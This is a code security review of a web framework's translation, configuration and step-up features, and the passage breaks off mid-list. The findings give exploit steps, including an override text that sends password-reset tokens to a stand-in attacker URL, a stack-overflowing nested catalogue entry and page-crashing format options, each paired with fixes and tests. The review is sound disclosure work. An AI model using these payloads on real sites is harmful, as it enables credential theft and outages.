# Seventeenth-pass security review — 2026-12-15

**Nothing was executed.** No cargo, npm, docker or test command was run for this review. Every claim below comes from reading `foundation` at `cd40598` with `git show`, `git diff aa28ea8 cd40598`, `git grep` and file reads. The reviewer wrote none of this code.

**Scope.**

1. The sixteenth-review fixes:
   - G1–G18, G22 and G25;
   - the kernel, admin and entity `sixteenth_review.rs` files and kernel `sixteenth_review_gate.rs`;
   - the roadmap's "Open items";
   - the existing tests the fix and integration agents changed.
2. Interface translation:
   - `corlith-i18n`: catalogue checks, `Message`/`Text`/`msg!()`, the task-local language;
   - the compiled catalogue and `frontend/src/lib/messages.ts`;
   - `/interface/<lang>/<scope>.<hash>.json` and the Inertia version;
   - site overrides and package catalogues.
3. Configuration translation:
   - `ConfigSchema::translatable`, overlays, `apply`, `get_in`/`list_in`;
   - the per-language permissions, import and export, and the admin pages.
4. The integration commits `6e87715..cd40598`.

Line numbers are at `cd40598`.

**Labels.**

- **Confirmed by reading:** I followed the code path in the source.
- **Suspected:** plausible from the code, but it depends on runtime, browser, database or concurrency behaviour that was not observed.
- Comments, docs, test names and commit messages were treated as claims, not evidence.

Under `docs/AGENTS.md` rule 11, "fixed" here means "fixed by reading". Each exploit test still has to be seen to fail with its guard reverted.

**How the work was split.** Three delegated passes each read one area independently:

1. the G fixes other than G4 and G8, and the changed tests;
2. interface translation;
3. configuration translation and the integration commits.

I did the G4 step-up coverage and G8 (`224cf73`) myself. I also spot-checked the delegated passes' main claims against the source:

- `catalogue.rs:157-168` (`forbidden_char`) and `:193-219` (`brace_depth`);
- `corlith-mail/src/template.rs:300-345` (`piece`);
- `search.rs:84-86` and `access.rs:625-635` (`access_hooked`);
- `entity/src/service.rs:755-770` (refusal on a pending referrer);
- `entity/src/config.rs:373-376` (`delete` without cascade);
- `frontend/src/lib/menu-tree.ts:52-65` (`nextLinkId`).

---

## Summary

- **Sixteenth-review fixes:**
  - **Fixed at the invariant (by reading):** G2 (one writer, correct ordering), G3/G15 (integrity and collection), G5, G9, G10, G11, G13, G14, G22 and G25.
  - **Fixed for the reported path only:**
    - **G1:** the rename is fixed for every schema. The unstaged-revert ancestor check was not built (H8), and routing fails closed on `pending` only, not on `stage`.
    - **G4:** the gate covers accounts, roles, grants, tokens, configuration import and plugin consent. Step-up gaps remain (H3).
    - **G6:** cross-source eviction is fixed; within-source eviction remains.
    - **G8:** correct for the stated invariant; residuals listed below.
    - **G18:** improved; gaps remain.
  - **Bypassable:** G7. Access modules that use only `restrict_query` are not counted, and one client spends the whole anonymous share (H4).
- **Interface translation:**
  - Two Medium findings:
    - **H1:** an override holder can put template code into account mails, which steals password-reset tokens.
    - **H2:** a quote inside variant text hides brace nesting from the pre-check, so a catalogue can overflow the parser's stack.
  - Prefix enforcement, escaping, catalogue caching and the task-local language hold.
- **Configuration translation:**
  - The central guarantee holds: an overlay changes only marked strings.
  - The lifecycle is weak (H7): an overlay outlives its original and attaches to a successor with the same id or name, and nothing ties it to the text it translated.
- **No changed existing test was weakened.** Two new tests are weaker than their names say:
  - The G2 admin test never asserts *why* each save was refused.
  - The G7 test's "never starves page views" half is trivially true.

**Counts (new findings):** 0 High, 2 Medium, 5 Low-Medium, 12 Low (three partly suspected), Info as listed.

---

## Part 1 — sixteenth-review fixes: verdicts

| ID | Verdict | Evidence (`cd40598`) | Bypass / what remains |
|---|---|---|---|
| G1 | **Reported path only** | `bundle_rename.rs:109-126` rewrites every registered schema in the gate transaction (`ConfigStore::rename_bundle`, `entity/src/config.rs:382-412`). That covers stage sets (`stages/mod.rs:345-357`), listings, search settings and index rows, placements, path patterns, `system.site`, displays and overlays (`carry_overlays`). `ConfigSchema::rename_bundle` is a required method (`config.rs:154`). | **H8:** the unstaged `revert` (`access.rs:1557-1605`) still copies never-promoted pending revisions. Routing and the guard fail closed only on `pending.is_some()` (`access.rs:~645-654`, `stages/mod.rs:682-694`), not on `stage`. A save racing a rename is not under `sync_guard` (Info, suspected). |
| G2 | **Fixed at the one writer** | `paths/changes.rs:809-880` `check_held` runs before the save (`admin/content.rs:578`). `apply_form` runs only after the save succeeds (`:602-625`), so a refused move writes nothing. Covered: the alias (original and translation slot), metadata including `noindex`, and the menu place. `MoveRequest` has no schedule (`stages/items.rs:76`). | Info: there is a check-then-act window. `place_item` (`changes.rs:611-664`) re-adds the link with `enabled: true` when the place counts as "same", so a `menus.administer` holder's pending save re-enables a disabled link. |
| G3/G15 | **Fixed at the invariant** (integrity, collection) | `insert_pending` writes `entity_pending_references` (`storage.rs:509`), and `promote` clears it (`:470`). `entity.pending_saved` records the files. `plan_delete` refuses on a pending referrer (`service.rs:760-770`), rechecked inside the transaction (`:635-645`). | New: H9 (the references list leaks a pending version's references) and H10 (a pending referrer blocks every delete, whatever the policy). |
| G4 | **Reported path only** | `require_step_up` (`governance/mod.rs:1086-1091`) is called in `create_user`, `update_user`, `set_user_status`, `save_grants`, `grant`, `create_role*`, `update_role*` and `delete_role`. `api_tokens::create` (`api_tokens.rs:270`). `require_second_factor` is called in `import_config` (`:2931`) and in plugin enable, approve, removal, recover and publisher-key revocation. The window is in the session (`principal.rs:70-99`), bound to the account id, and needs a `SteppedUp` proof. | **H3.** No step-up for: `delete_user`; plugin `install` (a same-key upgrade activates new code at once), `activate`, `rollback`, `reject`; interface overrides (see H1). The window is bound to the session, not to a credential epoch, so a copy of the session cookie inherits it. See Part 3. |
| G5 | **Fixed at the invariant** | `detaching` is set only by `validate_hook` for `Check::Detach` (`service.rs:1498-1502`). Host input is whitelisted (`host.rs:345`). The app wires `KernelHost::with_access` (`app.rs:844`). `LIVE_NEEDS_REVIEW` (`stages/mod.rs:722-727`). `promote` compares the row with the pending version's base (`service.rs:371-404`). | Info: (1) presave handlers may change title and fields during a Detach save, and the guard exempts it. (2) `pending_base_holds` picks the base by wall-clock `created_at` (`:387`); walk `parent_id` instead. |
| G6 | **Fixed for cross-source eviction** | Capture queue split by severity with a per-origin cap (`events.rs:1015-1028`). Admission keyed by call site (`:608-614`). Errors have their own budget (`:586-589`). Prune per source (`:833-897`). | Low (suspected): anonymous throttle warnings share source `auth` with genuine auth records and push them past `MAX_ROWS` within hours. |
| G7 | **Bypassable** | `HOOKED_ANONYMOUS_SEARCHES_PER_MINUTE = 20`, `SEARCHES_PER_MINUTE = 30` (`search.rs:84-86`). `access_hooked` (`access.rs:625-635`). | **H4.** |
| G8 | **Fixed for the stated invariant** | `governance/mod.rs:2304-2331` | See "For the human reviewer of 224cf73". |
| G9 | Fixed | `mark_changes && administrator_holds` in `delete_role` | — |
| G10 | Fixed | An email or password change of an account that must enrol needs `user.two_step.reset`; an address change voids codes | The notice to the old address is not built (documented). |
| G11 | Fixed | `check_setup_code` goes through `admit_client`; the setup is voided after 5 wrong codes | — |
| G12 | Epoch case not reproduced; idle expiry open | — | As documented. |
| G13 | Fixed | `pending_chain` hides every non-current revision past `MAX_WALK` (`stages/items.rs:~273-284`) | — |
| G14 | Fixed | `retired_moves` compares the from-stages, target, liveness, `not_by_author` and `note_required` (`stages/config.rs:171-202`). Moves into live stages are restricted. | Info: adding a bundle to a set widens existing move grants to that type. |
| G16 | Partly | The window is one 300-row budget | Hook-hidden rows still fill it (documented). |
| G17 | Defensive change | — | — |
| G18 | **Improved; gaps** | `events.rs:262-281` | Still kept: `pwd=…`, `pw=`, `pin=`, `passphrase: three words`, `userPass=abc1`, 8-digit codes. CamelCase names are caught only by accident (when the run reaches 16 characters). |
| G22 | Fixed | Enrolment mail sent as sensitive | — |
| G25 | Fixed | `replace_provider` (`stages/mod.rs:589-595`) | — |

**Changed existing tests: none weakened (confirmed by reading).**

- **Entity `stages.rs` `a_pending_revision_leaves_the_row_as_it_is`:** adds a Conflict assertion for promoting over a changed row and re-saves before promoting. Every original assertion is kept; the old direct promote was the G5 bug.
- **Admin `events.rs` `floods_and_age_are_bounded`:** the arithmetic follows the per-source prune. A new assertion checks that the plugin's newest five records are the ones kept.
- **Admin `tests/common` `login()` / `sign_in()`:**
  - `sign_in()` is byte for byte the old `login()`. It confirms nothing in the database.
  - The F5 test (`fifteenth_review.rs:360`) and the G12 test (`sixteenth_review.rs:371`) exercise what they did before.
  - Side effect: every other admin test that uses `login()` now runs stepped up (`common/mod.rs:93-109`). Apart from the G4 test, the suite therefore no longer shows that any privileged change is refused *without* a step-up. That is a coverage gap, not a weakening.
- **G7 admin test (`736d323`):**
  - Loosened, and it still exercises the share: the loop stops below the client budget, so a 429 must come from the share.
  - "Never starves page views" is trivially true, because the hook is in process with no admission budget.
  - The test itself shows one client using up everyone's share (H4b).
- **`paths.rs` alias regeneration (`362a6a6`):** only the wait changed, from 200 to 1200 iterations; the assertions are the same.

**New tests.**

- The G1, G3, G15 and gate tests exercise their guards.
- `g5_a_promotion_never_silently_undoes_a_change_to_the_row` makes the change with raw SQL and no revision. It does not cover the realistic case of a detach revision made after the pending save.
- `g2_a_pending_save_changes_no_public_address_or_metadata` never asserts that each save was refused with `HELD_WITH_REVIEW`, so a refusal for any other reason also passes. It does not cover the menu, a translation slot alias, or a publishing save being allowed.

**Roadmap honesty.**

- **G7:** the item says a plugin's anonymous budget "is never spent by searches alone". H4 refutes that.
- **G1:** the item does not say that the revert check was not built (H8).
- **G3/G15:** the item does not mention the delete pinning (H10).
- **G6:** the item is silent on within-source eviction.

---

## Part 2 — new findings

| ID | Title | Severity | Basis |
|---|---|---|---|
| H1 | An interface override injects template code into account mails (private-use markers): password-reset tokens and enrolment codes are sent to an attacker URL | Medium | confirmed by reading |
| H2 | A `"` in variant text hides brace nesting from `brace_depth`: a package catalogue, override or import overflows `fluent-syntax`'s stack | Medium | bypass confirmed by reading; the crash suspected |
| H3 | Step-up gaps: deleting accounts, plugin install/activate/rollback/reject, interface overrides; the window follows a copied session | Low-Medium | confirmed by reading |
| H4 | G7 bypass: `restrict_query`-only access modules are not counted, and one client spends the anonymous share for everyone | Low-Medium | confirmed by reading |
| H5 | Catalogue formatting options are not checked by value: `Intl` throws and the page (the Interface page included) renders blank | Low-Medium | confirmed by reading (browser behaviour suspected) |
| H6 | A package catalogue or an override retitles permissions on the grant page, unlike what the install review showed | Low-Medium | confirmed by reading |
| H7 | Configuration overlays outlive their original and attach to a successor with the same id or name; nothing ties them to the text they translated | Low-Medium | confirmed by reading |
| H8 | The unstaged revert copies never-promoted pending revisions into the row (G1 fix not built) | Low | confirmed by reading |
| H9 | The references page lists a pending version's references to people who may not see it | Low | confirmed by reading (the media "used by" list suspected) |
| H10 | A submit-only contributor pins any referenced entity against deletion | Low | confirmed by reading |
| H11 | Overlays of the language made default override the base text; overlays of a removed language come back with it | Low | confirmed by reading |
| H12 | A formatted member's translation follows its original into a wider format | Low (latent) | confirmed by reading |
| H13 | Override saves read outside the lock: lost updates, and a stale node restores a removed override | Low | confirmed by reading |
| H14 | Invisible characters that are still allowed in messages and not revealed to reviewers | Low | confirmed by reading |
| H15 | Every request hashes the overrides and all package catalogue sources; rebuilds have no single-flight | Low | confirmed by reading |
| H16 | G6 within-source eviction of `auth` records | Low | suspected |
| H17 | G18 redaction gaps that remain | Low (latent) | confirmed by reading |
| H18 | The render service caches catalogues by an unchecked caller-supplied hash | Low | suspected |
| H19 | G8 residuals: the undeclared branch ignores `restricted`, dead grants, saves refused on a stale instance | Low / Info | confirmed by reading |
| H20 | Info items | Info | see each |

### H1 (Medium; confirmed by reading). An override injects template code into account mails.

- **What:**
  - `crates/corlith-mail/src/template.rs:328-336`: `piece()` turns everything between `U+E000` and `U+E001` in the *formatted message text* into `{{ <name> }}`, unchecked. The markers are meant to come only from `var()`.
  - `forbidden_char` (`crates/corlith-i18n/src/catalogue.rs:157-168`) refuses controls, bidirectional controls and a few invisible characters, but not private-use characters. `check_override` therefore accepts them.
  - Mails are composed from the overridden text at send time (`template.rs:255-264`, `:284-296`).
- **Exploit:**
  1. A holder of `interface.override` overrides `mail-reset-outro` with text that uses only the allowed variables and contains `https://evil.example/r?t=\u{E000}link|urlencode\u{E001}`. The permission is restricted but is given to non-administrators by design.
  2. They ask for a password reset for a full administrator. The real mail carries the real reset token inside the attacker's URL.
  3. In the HTML part, `\u{E000}("<" ~ "a href=…" ~ link ~ ">Reset<" ~ "/a>")|safe\u{E001}` produces raw markup. `looks_like_markup` sees no tag, because `<` is followed by `"`.
  4. The same works for the two-step enrolment mail and its `code`.
  5. **With H3:** a stolen administrator session (no step-up needed for overrides) does the same, so session theft becomes credential theft of every account that resets its password.
- **Fix (invariant: catalogue text is never template code):**
  - Refuse private-use characters (Co) and noncharacters in every catalogue and override text (`forbidden_char`).
  - In `piece`, accept a marker only when its name is exactly one of that template's variables (an allow-list of `[a-z_]+`); otherwise write it as text.
  - Better: use a random marker per render that no catalogue text can know.
- **Exploit tests:**
  - `crates/corlith-i18n/src/lib.rs`: add a private-use case to `hostile_overrides_are_refused`.
  - `crates/corlith-kernel/tests/mail.rs`: `an_override_cannot_inject_template_code_into_mail`. A marker smuggled into the catalogue in the test is written literally, and the token appears only in the real link.

### H2 (Medium; bypass confirmed by reading, crash suspected). A quote hides nesting from the brace-depth guard.

- **What:**
  - `brace_depth` (`catalogue.rs:193-219`) treats `"` at depth > 0 as the start of a string literal (`:214`), until the next `"` or newline.
  - Inside a select variant's *text*, `"` is ordinary text. Every `{` after it on that line goes uncounted.
  - `fluent-syntax` recurses with no limit (`get_placeable` → `get_expression` → `get_inline_expression` → `get_placeable`). The roadmap notes that the guard exists because the parser otherwise overflows its stack.
- **Exploit:** a package catalogue entry such as

  ```
  pkg-x-a = { $n ->
     *[o] "{{{{ …60 000… 1 …}}}}
  }
  ```

  - The guard reports depth 1, and parsing aborts the process.
  - Reached through `Package::catalogues` in `Files::finish` (`package.rs`) on every package read, upload or fetch, suspected to be before the trust decision.
  - Also through `set_packages`, the override save (capped at 4 KiB, still about 4000 levels) and configuration import (`OverridesSchema`).
- **Fix (invariant: no text reaches the parser whose nesting has not been bounded):**
  - Count every `{` in the raw text, strings included. The framework catalogues still fit the limit.
  - Or run a lexer that knows where an expression is expected.
  - Defence in depth: parse on a thread with a fixed large stack, or inside `stacker`.
- **Exploit tests:**
  - `catalogue.rs`: `a_quote_in_variant_text_does_not_hide_nesting`.
  - `package.rs`: a case in `hostile_catalogues_refuse_the_package`.

### H3 (Low-Medium; confirmed by reading). Step-up coverage gaps.

See Part 3 for the full classification.

- **What:** the privileged writes that a session alone can still make are listed below.
  1. **`DELETE /admin/people/{id}`** (`admin/people.rs:206` → `governance::delete_user`, `mod.rs:2220`): no step-up. A stolen administrator session deletes every other administrator (only the last is kept) and every editor. This destroys rather than escalates, but it is irreversible, and it takes away the victims' ability to respond.
  2. **Plugin `install`** (`governance/plugins.rs:362`), **`activate`** (`:858`), **`rollback`** (`:892`), **`reject`** (`:559`): none needs a password or code.
     - The manager activates at once an upgrade signed by the pinned key that asks for nothing new (`corlith-plugin/src/manager.rs:1908-1910`, `:2230-2300`), unless the site's install gate or release age holds it.
     - On a site whose install policy accepts unsigned packages, the pin is "unsigned", so a stolen session uploads new code that runs under the existing grant.
     - `activate` can return to a retained older version with a known flaw.
     - The new code gets no new authority over accounts, but it does get new behaviour under the existing capabilities, for example content write or outbound HTTP.
  3. **`PUT /admin/interface`** (`admin/interface.rs:157-187` → `save_overrides`): no step-up, by decision. The permission is restricted *because* "the wording of warnings and confirmations is part of what keeps people safe" (`language/interface.rs:39-41`).
     - A stolen session can rewrite the sign-in, step-up and two-step wording for every visitor, for example "send your code to …".
     - With H1 it can read password-reset tokens.
  4. **The window belongs to the session, not to a request or a credential epoch** (`principal.rs:77-99`). Anyone with a copy of the cookie inside the ten minutes after the owner's step-up inherits it.
     - The epoch still ends the session on a password change (`principal.rs:147-163`), so this is bounded.
     - It is inherent to a window, and is recorded here as Info.
- **What holds:**
  - Opening the window needs the password, plus a code while the account is enrolled.
  - The code is replay-protected (`auth/two_step.rs:1174-1192`, compare-and-swap on `last_step`), and a recovery code is used up.
  - The window cannot be opened by CSRF (a token plus the password are required), by a pending sign-in (`user_id` is `None` until signed in), or by another account (it is bound to the user id, `principal.rs:96-98`).
  - Sign-out flushes the session (`corlith-http/src/session.rs:284-287`). Sign-in cycles the id and keeps data, but the record is bound to the account.
  - "Sessionless code is exempt" is safe today:
    - API tokens build `Origin { session: None }` (`api/auth.rs:131-135`), but no API route reaches a gated write. The only governance write is `revoke_current_token` (`api/handlers.rs:318-332`).
    - Session-cookie API callers carry a session and `stepped_up: false`, so they are refused.
    - Plugins, the system, token holders and schedules (`editorial/schedule.rs:971`) are either powerless or call no gated function.
  - **Fragility:** the exemption depends on the caller remembering `from_origin`. `Actor::user(id)` and `Actor::principal(p)` default to `session: None` (`governance/mod.rs:946-964`), which *exempts*. A future handler that builds `Actor::principal(&principal)` (as `stages/items.rs:1059` does for an audit record) instead of `principal.actor()` silently skips the step-up.
- **Fix (invariant: a change that is irreversible, or that alters what users are told about credentials, needs the step-up; the exemption must fail closed):**
  - Add `require_step_up` to `delete_user`, the plugin `install`, `activate`, `rollback` and `reject`, and `save_overrides`.
  - Make `Origin` record "how authenticated" explicitly (`Session`, `Token`, `Cli`, `System`), so that `Actor::user` without an origin is refused by `require_step_up` rather than exempt.
- **Exploit tests (`crates/corlith-admin/tests/seventeenth_review.rs`):**
  - `h3_a_session_alone_cannot_delete_an_administrator`;
  - `h3_a_session_alone_cannot_activate_plugin_code`, with a same-key upgrade and an `activate` of a retained version;
  - `h3_a_session_alone_cannot_override_the_interface`.
  - Each uses `sign_in()`, not `login()`.
  - Kernel unit test: `require_step_up_refuses_a_user_actor_without_origin`.

### H4 (Low-Medium; confirmed by reading). G7 bypass.

- **What:**
  - (a) `access_hooked` (`access.rs:625-635`) counts only `entity.access` and the per-type and per-bundle `.access` hooks.
    - A plugin access module that implements only `entity.restrict_query`, the usual pattern for list access, is not counted.
    - Every per-row `allows` still runs `restrict_query` with a distinct `Ids` payload (`access.rs:1033-1040`, `:1114`), so the decision cache misses.
    - Each search makes up to 300 plugin calls, uncapped by the share. This is the original G7 exploit at about 30 % of the old cost.
  - (b) The share is process-wide: 20 searches a minute (`search.rs:84`), while one client may make 30 (`:86`).
    - A single address spends the share every minute, and every other anonymous search answers 429.
    - The share is per process, so it is N× on N instances.
- **Fix (invariant: no one client can spend another's search allowance, and every plugin call a search makes is charged to search):**
  - Charge the plugin calls actually made during a search to a search partition.
  - Cap any one client (per /64 and per /48) at a small fraction of the share.
- **Exploit tests (admin `sixteenth_review.rs`):**
  - `g7_a_restrict_query_module_is_counted_in_the_anonymous_share`;
  - `g7_one_client_cannot_spend_every_visitors_search_share`.

### H5 (Low-Medium; confirmed by reading, browser suspected). Formatting options crash pages.

- **What:**
  - `catalogue.rs:383-399` checks option names and that they are literals, but not their values.
  - `messages.ts:225-245` builds `Intl.NumberFormat` / `DateTimeFormat` without a try/catch, and there is no error boundary in `frontend/src`.
  - Rust clamps the same values (`locale.rs:126-127`), so the server accepts them.
- **Exploit:** override a message that the Interface page or every page uses, for example `common-size-*`, with:
  - `{ NUMBER($count, minimumFractionDigits: 999) }`;
  - `style: "currency"` (no currency given);
  - `dateStyle: "x"`.

  The page renders blank. When the message is on the Interface page, the override cannot be undone from the interface. A package can do this to its own messages.
- **Fix:** check option values on the server (digits 0–20; `style` ∈ {decimal, percent}; styles ∈ {full, long, medium, short}; booleans), and fall back to plain formatting on any `Intl` error.
- **Tests:** `option_values_are_checked` (`catalogue.rs`); `bad Intl options never throw` (`frontend/src/lib/messages.test.ts`).

### H6 (Low-Medium; confirmed by reading). Permissions retitled after review.

- **What:**
  - `declared_permissions` uses `Text::translatable("pkg-<id>-permission-…", spec.title)`.
  - `message.rs:171-194` prefers the catalogue's text whenever it has the id, in English too.
  - The grant page shows that title (`admin/people.rs:245`), while the install review shows the manifest title (`manager.rs:4457`).
- **Exploit:**
  - A package's restricted permission, reviewed as "Full control of X", appears on the grant page as "View public pages".
  - An earlier version can ship titles for ids it does not declare yet.
  - Override holders can do the same to framework permission titles and descriptions.
- **Fix (invariant: what is granted is shown under the name that was reviewed):**
  - Grant pages show the manifest or framework English title beside any translation, and keep the restricted badge.
  - Or require a package's English catalogue entry for a permission to equal its manifest title.
  - Refuse overrides of `*-permission-*`, step-up, two-step and `mail-*` ids, or flag them as security wording that needs full authority.
- **Test:** `a_package_catalogue_cannot_retitle_its_permissions` (`crates/corlith-admin/tests/interface.rs`).

### H7 (Low-Medium; confirmed by reading). Overlays outlive their original.

- **What:**
  - `ConfigStore::delete` (`entity/src/config.rs:373-376`) does not cascade to overlays.
  - Overlays are keyed by ids and machine names, so reordering is safe. But `nextLinkId` (`frontend/src/lib/menu-tree.ts:52-65`) reuses `highest + 1`, and fields, bundles, menus, listings, stage sets and placements can all be recreated under an old name.
  - A rename onto the name of a deleted bundle adopts any leftover overlay (`bundle_rename.rs:63` checks only that the bundle does not exist).
  - Nothing records which original text an overlay translated, so a changed original keeps its old translation and nothing marks it outdated.
- **Exploit:**
  1. French `links.link-3.title = "Se connecter"` translates a link to `/login`.
  2. Link-3 is deleted, and later an external link is added, which gets id `link-3`.
  3. French visitors see "Se connecter" on the external URL.
  4. Likewise, a new `news` bundle inherits the old French help texts.
- **Fix (invariant: an overlay text applies only to the original text it translated):**
  - Store a digest of the original text per key, and have `apply` skip any key whose original changed (shown as outdated in the admin).
  - Delete overlays in the same transaction as their document (`delete`, import deletions, bundle deletion).
  - `carry_overlays` replaces, never merges with, an overlay already at the target name.
- **Tests (`crates/corlith-kernel/tests/config_translation.rs`):**
  - `attack_a_deleted_menu_links_translation_does_not_title_its_successor`;
  - `attack_a_recreated_document_inherits_no_overlay`;
  - `attack_a_rename_onto_a_deleted_bundles_name_inherits_no_orphan_overlay`;
  - `a_changed_original_hides_its_stale_translation`.

### H8 (Low; confirmed by reading). Unstaged revert copies pending revisions.

- **What:** the third part of the G1 fix was not built (`access.rs:1557-1605`).
- **Exploit:**
  1. An item has a pending revision R that was replaced and never promoted.
  2. An administrator removes the type from its set, which is allowed when no item has a pending version.
  3. An editor `POST`s `/admin/content/content/{id}/revisions/{R}/revert`, and R's embargoed text goes public.
- **Fix:** refuse a revert to a revision that was never current. Check that it is on the row's chain of current revisions, or that its stage was live.
- **Test:** kernel `sixteenth_review.rs` `g1_a_revision_never_published_is_not_reverted_into_the_row_after_unstaging`.

### H9 (Low; confirmed by reading; media suspected). Pending references listed.

- **What:**
  - The references page (`admin/content.rs:843-884`) now receives pending rows from `references_to`.
  - Each row is shown when the viewer may view the source row and the field (`:861-867`). Whether they may see the *pending version* is never checked.
- **Exploit:** an editor without `view_unpublished` opens a term's references page and learns that published article X's embargoed pending version tags "Acme". The media "used by" list probably leaks the same way.
- **Fix:** apply the `hidden_revisions` decision to pending referrers in every listing of references and file usage.
- **Test:** `g15_a_pending_reference_is_not_listed_to_those_who_may_not_see_the_version`.

### H10 (Low; confirmed by reading). Delete pinned by pending versions.

- **What:** `service.rs:760-770` refuses the delete for any pending referrer, whatever the policy (`set_null`, `cascade`, `restrict`). No discard of a pending version exists (G23).
- **Exploit:** a submit-only contributor saves pending versions that reference a media item or term under a legal takedown. Deletes answer 409 until each pending version is published or re-saved. Under H9's fix, the administrator may not even see where those references are.
- **Fix:**
  - For `set_null` and `cascade`, detach inside the pending version (a new pending revision, `Check::Detach`).
  - Add an audited discard (G23).
  - Keep the refusal for `restrict` only.
- **Test:** entity `g15_set_null_detaches_a_pending_version_instead_of_pinning_the_target`.

### H11 (Low; confirmed by reading). Overlays of the default language and of removed languages.

- **What:**
  - `language_problem` runs in `save` (`language/configuration.rs:237-240`) before the lock (`:249`).
  - `get_in`, `localized` and `localize_value` (`entity config_translation.rs:464-489`, kernel `configuration.rs:123-159`) apply any language's overlay.
- **Effect:**
  - Make French the default language, and its overlays replace the base text for everyone. They can then be neither edited (`:238`) nor exported (`:377`).
  - Overlays of a removed language come back when the language is added again, although its translators' grants were retired.
- **Fix:**
  - Read the language settings under the lock.
  - The overlay reader returns nothing for the default language and for languages that are not configured.
  - Delete overlays when their language is removed.
- **Tests:** `attack_an_overlay_of_the_language_made_default_is_not_shown`; `overlays_of_a_removed_language_do_not_return_with_it`.

### H12 (Low, latent; confirmed by reading). A formatted translation follows a format change.

- **What:**
  - The format permission is checked against the original's format at save and import (`configuration.rs:185-217`, `:264-266`, `:339-345`).
  - `apply` (`entity config_translation.rs:342-353`) uses the original's *current* format.
  - No production schema uses `Formatted` today.
- **Exploit:** a translator holding only basic HTML stores markup. When the original moves to `full_html`, the translation renders unfiltered.
- **Fix:** record the format per translated key, and apply the translation only while the original's format equals it.
- **Test:** `attack_a_formatted_translation_does_not_follow_its_original_into_a_wider_format`.

### H13 (Low; confirmed by reading). Override read-modify-write outside the lock.

- **What:** `admin/interface.rs:169-177` reads the overrides from the cache, then `save_overrides` (`language/interface.rs:397-409`) writes the whole set under the lock.
- **Effect:**
  - Concurrent saves lose one change.
  - A node with a stale cache restores an override another administrator has just removed, for example a malicious one.
- **Fix:** read and modify inside the lock, from `config.on(lock.db())`.
- **Test:** `a_removed_override_is_not_restored_by_a_stale_save`.

### H14 (Low; confirmed by reading). Invisible characters allowed.

- **What:**
  - Still allowed by `forbidden_char`:
    - U+00AD, U+034F, U+115F/1160/3164/FFA0, U+180E;
    - U+2028/2029;
    - tag characters, variation selectors, private use (H1) and noncharacters.
  - `reveal_invisible` (`lib.rs:360-372`) misses most of them.
- LRM, RLM, ZWJ, ZWNJ and ALM are allowed by design; within what an override holder may write anyway, they add little.
- **Fix:** refuse general categories Cf, Co and Cn except an explicit allow-list (U+200C–200F, U+061C), and reveal everything invisible on the review page.

### H15 (Low; confirmed by reading). Catalogue cost on every request.

- **What:**
  - `language/interface.rs:191-207`, `:271`: every request, anonymous ones and `/interface` included, reads and deserialises two override documents (up to 2000 × 2000 characters), re-serialises them, and hashes them together with every package catalogue source.
  - A rebuild has no single-flight, and `compile.rs:163-164` is O(n²).
- **Fix:**
  - Keep a generation counter, bumped on `set_packages` and when the overrides' tag is invalidated.
  - Allow one build in flight per language.

### H16 (Low; suspected). Within-source eviction (G6 residual).

- **What:** anonymous throttle warnings (`auth/throttle.rs:240`, `:249`; `account.rs:417`, `:707`) share source `auth` with genuine auth records. At 30 a minute per key, plus `events.dropped` summaries, they push older `auth` records past `MAX_ROWS` within hours.
- **Fix:** give anonymous-triggerable codes their own source, or reserve retention for the rest.

### H17 (Low, latent; confirmed by reading). Redaction gaps that remain (G18).

- **What is still kept:** as in the G18 row of Part 1.
- **Fix:**
  - Add `pwd`, `pw`, `pin` and `passphrase` to the secret names.
  - Apply the suffix rule at camelCase boundaries.
  - Redact runs of 6–8 digits.
- **Test:** extend `secrets_never_survive_redaction`.

### H18 (Low; suspected). The render service's catalogue cache.

- **What:** `frontend/src/render.tsx` `messagesOf` keys its cache by the caller's `catalogueHash` without checking it against the content.
- **Effect:** anyone able to reach the service plants text under a real hash for later server-rendered pages. The service listens on loopback or a private network (`ssr.tsx`).
- **Fix:** hash the catalogue in the service.

### H19 (Low / Info; confirmed by reading). G8 residuals.

See the section for the human reviewer below.

### H20 — Info

- **Translators' view:**
  - `Admin/ConfigTranslation` shows every translatable document's original text to a translator for any one language, disabled menu links and placement text included (`admin/src/config_translation.rs:109-131`, `:147-172`).
  - The `PUT` tells "not found" from "nothing to translate", which is an existence oracle for configuration names (`configuration.rs:252-261`).
- **Decisions on translated copies:**
  - Which decisions:
    - the admin listing redirect (`admin/src/listings.rs:385-399`);
    - stage moves and the effective stage (`admin/src/stages.rs:280-300`, `stages/items.rs:413-440`);
    - which fields a save accepts (`display.rs:779-804`);
    - placement conditions (`themes/placements.rs:475-488`).
  - They are safe only because `apply` writes nothing but marked strings, and no decision reads a marked member.
  - Decide on the original, or add a test that no marked pointer is a decision input.
- **Bundle-rename carry:** a document that no schema moved, but whose name contains `<type>.<old>`, has its overlay carried to a name with no original.
- **The admin catalogue is public:** `/interface/<lang>/admin.<hash>.json` needs no session. It reveals installed package ids and their admin text, and the site's overrides of admin messages. The public scope holds no package text.
  - Plugin pages getting the admin catalogue (`4351fab`, `language/interface.rs:253-255`) exposes nothing beyond that.
- **Stale package catalogues:** after the last package is uninstalled, its catalogues stay served until restart, because `enter` syncs only while `any_package_installed()` (`interface.rs:268-270`).
- **Overrides drop attributes:** an override replaces the whole message, so its `.attr` labels fall back to showing the id.
- **Mail language:** account mails take the language of the request that triggers them. Mails composed in jobs use English. This is the wrong language, not a leak.
- **`set_page_status` (`4351fab`):**
  - It replaces only a 200. A 409 version conflict carries no body, so keeping it leaks nothing.
  - The search 429 cannot be bypassed, and a plugin's 403 or 404 still applies.
- **The G5 Detach save trusts presave output, and its base is chosen by wall clock:** see the G5 row.
- **A save can race a rename (G1):** `stage` is not a fail-closed signal. Make the guard fail closed when `original.stage.is_some()` and no set covers the type.
- **Session-scoped step-up window:** see H3 item 4.

---

## Part 3 — step-up coverage (G4)

Every gate entry point that takes a user actor through an admin `POST`/`PUT`/`DELETE`, classified.

**Gated by `require_step_up` (session window):**

- people: `create_user`, `update_user`, `set_user_status`;
- grants: `save_grants` (permissions page and text-format roles), `grant`;
- roles: `create_role`, `create_role_with_grants`, `update_role`, `update_role_with`, `delete_role`;
- `api_tokens::create`.

**Gated per request:**

- **Password per request plus the window's second factor:** `import_config` (`governance/mod.rs:2931`); plugin `enable`, `approve`, `recover_version` and `revoke_publisher_key`.
- **Removal of a security-critical plugin:** `disable`, `uninstall` and `save_settings` go through `removal_authority`. A plugin whose removal list is empty needs nothing for these (Info).
- **Two-step changes:** `start`, `confirm`, `remove`, `replace_recovery_codes`, `reset` and `issue_enrolment_code` each take the password and code per request.

**Not gated (session alone):**

- **Authority or credential relevant: H3.**
  - `delete_user`;
